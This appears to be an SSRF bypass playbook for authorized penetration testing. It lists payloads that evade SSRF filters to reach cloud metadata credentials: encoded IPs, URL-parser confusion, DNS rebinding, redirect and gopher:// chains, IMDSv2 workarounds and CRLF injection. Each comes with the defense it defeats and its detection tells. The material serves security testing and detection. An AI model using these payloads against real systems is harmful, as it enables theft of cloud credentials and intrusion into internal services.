# SSRF Bypass Playbook — `godmode-ssrf`

Each technique is paired with the **defense it defeats** and the **observable it leaves**. Authorized testing only. **Learn the client first** (from the OAST `User-Agent`): does it follow redirects, resolve DNS server-side, allow non-http schemes, set custom headers? Craft against that, don't spray.

---

## 1. Why most SSRF filters fail

The root cause of nearly every bypass below: the app **validates a string or a first DNS answer, then connects separately**. Split "what the validator sees" from "what the HTTP client dials" and you win. The only robust fix is **resolve once → validate the resolved IP → connect to that exact IP**.

---

## 2. IP-encoding bypass (defeats string denylists)

| Representation | 127.0.0.1 | 169.254.169.254 |
|---|---|---|
| short | `127.1`, `0`, `0.0.0.0` | — |
| decimal | `2130706433` | `2852039166` |
| hex | `0x7f000001` | `0xA9FEA9FE` |
| octal | `0177.0.0.1` | `0251.0376.0251.0376` |
| dotted-hex | `0x7f.0x0.0x0.0x1` | — |
| IPv6 loopback | `[::1]` | — |
| IPv4-mapped IPv6 | `[::ffff:127.0.0.1]` | `[::ffff:169.254.169.254]`, `[::ffff:a9fe:a9fe]` |
| wildcard DNS | `127.0.0.1.nip.io`, `localtest.me` | `169.254.169.254.nip.io`, `169-254-169-254.sslip.io` |

**Defeats:** regex/string denylists of literal internal IPs. **Observable:** non-decimal host forms in URL params; lookups to `nip.io`/`sslip.io`.

> **IPv4-mapped IPv6 is the current high-value gap** (Monsta FTP, 2025): denylists that only model IPv4 pass `[::ffff:169.254.169.254]`. Also try mixed/overlong octal and unicode digit lookalikes.
> Library-level misclassification is real: node `ip` <= 2.0.1 `isPublic()` treated `127.1`, `01200034567`, `012.1.2.3`, `000:0:0000::01` and `::fFFf:127.0.0.1` as public (CVE-2024-29415). Test the exact forms in that CVE against JS validators.
> Alibaba Cloud metadata lives at `100.100.100.200`, which RFC1918/link-local denylists miss (it is in 100.64.0.0/10 shared address space).

---

## 3. URL-parser confusion (defeats host allow/deny by string)

```text
http://expected-host.com@169.254.169.254/        # userinfo — client dials host after @
http://169.254.169.254#@expected-host.com/        # fragment splits validator vs client
http://169.254.169.254\@expected-host.com/        # backslash host (some parsers)
http://expected-host.com%2f%2e%2e@169.254.169.254/
http://169.254.169.254%2f%2e%2e/                   # dot-segment / path confusion
http://foo@evil?@169.254.169.254/
http://169.254.169.254：80/                          # fullwidth colon
```

**Defeats:** validators using a different URL parser than the HTTP client (Orange Tsai, "A New Era of SSRF", Black Hat USA 2017: e.g. `http://1.1.1.1 &@2.2.2.2# @3.3.3.3/` was read as three different hosts by urllib, requests and urllib2 of that era; current libraries fixed many, so re-test the pair the target actually uses). Unicode/fullwidth hosts only work where the client applies IDNA/NFKC after validation. **Observable:** `@`, `#`, `\`, `%2f`, fullwidth/unicode chars in URL params.

---

## 4. DNS rebinding (defeats resolve-then-validate without IP pinning)

The validator resolves the hostname (public IP → passes), the fetcher resolves **again** (your DNS now answers `169.254.169.254`).

```text
http://7f000001.c0a80001.rbndr.us/     # alternates 127.0.0.1 / 192.168.0.1
# or your own authoritative DNS with TTL=0, answering public then internal
```

- **Caching-defeat variant (Spray&Pray4Bind, Azure CVE-2025-29972, 2025):** fire many concurrent requests so one fetch resolves after the record flips, beating resolver caching.
- **Partial-fix bypass (Craft CMS CVE-2026-27127 / GHSA-gp2f-7wcm-5fhx, 2026):** a fix that only pinned/validated IPv6, or only one code path, still rebinds elsewhere.
- **Pinning defeated on one path (Budibase CVE-2026-54353, 2026):** DNS pinning applied everywhere except the most-used outbound path.

**Defeats:** TOCTOU between validation and fetch. **Observable:** app resolving one hostname twice with different answers; bursts of lookups to `*.rbndr.us` / attacker DNS; GuardDuty `InstanceCredentialExfiltration`.

---

## 5. Redirect-based bypass (defeats validation that only checks the first URL)

```text
# redirector validates clean, then:
HTTP/1.1 302 Found
Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/
# scheme downgrade on redirect past an http-only allowlist:
Location: gopher://127.0.0.1:6379/_<RESP>
```

**Defeats:** apps that validate the submitted URL but follow redirects to an unvalidated one. **Observable:** 30x-followed fetches ending at metadata/internal; chain depth.

---

## 6. Scheme bypass (defeats scheme blocklists)

```text
GopHer://   File://   gOpHeR://127.0.0.1:6379/_...     # case variation
# redirect from https:// to gopher://file:// (see §5)
# some clients honour scheme only after a redirect, skipping the up-front check
```

---

## 7. IMDSv2 bypass (defeats GET-only SSRF protection)

IMDSv2 requires a **PUT to get a token** and a **custom header** on the GET. GET-only SSRF normally can't do either. Routes when you *can*:

- **Full-control SSRF** (method + headers): do the PUT token dance (`arsenal.md` §3).
- **gopher://**: craft the raw HTTP request including the PUT and token header bytes.
- **Misconfiguration:** a PUT response **hop limit** above 1 lets the token reach a container behind an extra hop (AWS docs note 2 for container workloads); a sidecar or reverse proxy that adds the token or forwards your headers; an app that copies request headers into its outbound fetch. Truffle Security (2025) also describes reaching metadata past framework SSRF guards. Confirm the hop limit and any header-forwarding middleware.

**Defeats:** IMDSv2 session requirement when the deployment is imperfect. **Observable:** a `PUT /latest/api/token` from an unexpected process; IMDSv1 fallback calls.

---

## 7b. Blind SSRF made visible: redirect loops (Shah, 2025-06-23)

**Defeats:** blind SSRF where the app hides 200 responses but surfaces errors. A redirector that walks the
status code upward each hop (301 ... 305 ... 310), then 302s to the internal target, made one libcurl-based
app print every hop and the final internal response body; codes below 305 did not. Sketch in `arsenal.md` §10.
**Observable:** one fetch producing a long 3xx chain with non-standard codes.

## 7c. HTTP/2 CONNECT tunnelling (flomb, 2025-09-15)

**Defeats:** network egress controls in front of internal services, when an internet-facing proxy (Envoy
`allow_connect`, Apache `AllowCONNECT`) accepts HTTP/2 CONNECT. Each stream `CONNECT host:port` returns
`:status 200` (open) or 503 + `RST_STREAM` (closed); many probes share one connection. **Observable:**
CONNECT streams in proxy access logs, many `:authority` values per connection.

---

## 8. Open-redirect / allowlist-trust chain (defeats domain allowlists)

If only `trusted.com` is allowed, find an **open redirect** on `trusted.com` that forwards to `http://169.254.169.254/…`. The validator sees the allowlisted host; the client follows the redirect inward. (See `godmode-open-redirect` where present.)

---

## 9. HTTP-layer tricks

- **Parameter pollution:** `?url=https://ok&url=http://169.254.169.254/` — validator checks one, backend fetches the other.
- **Chunked / content-type confusion** so a body-inspecting WAF doesn't reassemble the payload.
- **CRLF in the URL** to inject headers (`%0d%0a`) where the client builds the request from the raw string — can forge the `Host`/`Metadata` header the cloud requires.

---

## 10. sqlmap-style automation note

`ssrfmap` and `gopherus` already encode many of these; still **fingerprint the client** from the OAST `User-Agent` before relying on redirects/gopher — many fetchers strip non-http schemes or don't follow 30x.

---

## Detection note (for the report)
Tells: outbound requests to `169.254.169.254` / `metadata.google.internal` / link-local / RFC1918; lookups to `*.oast.site` / `*.rbndr.us` / `nip.io`; URL params with `@`/`#`/decimal-hex hosts / `gopher:`/`file:`; a hostname resolved twice with differing answers; `PUT /latest/api/token` from an odd process; CloudWatch `MetadataNoToken` > 0; GuardDuty `InstanceCredentialExfiltration.OutsideAWS`/`.InsideAWS`. VPC flow logs do **not** record traffic to 169.254.169.254, so use host EDR/proxy logs for the connection itself. The bypass reaching metadata **without tripping egress controls** is itself the finding — map it to the control that should have stopped it.
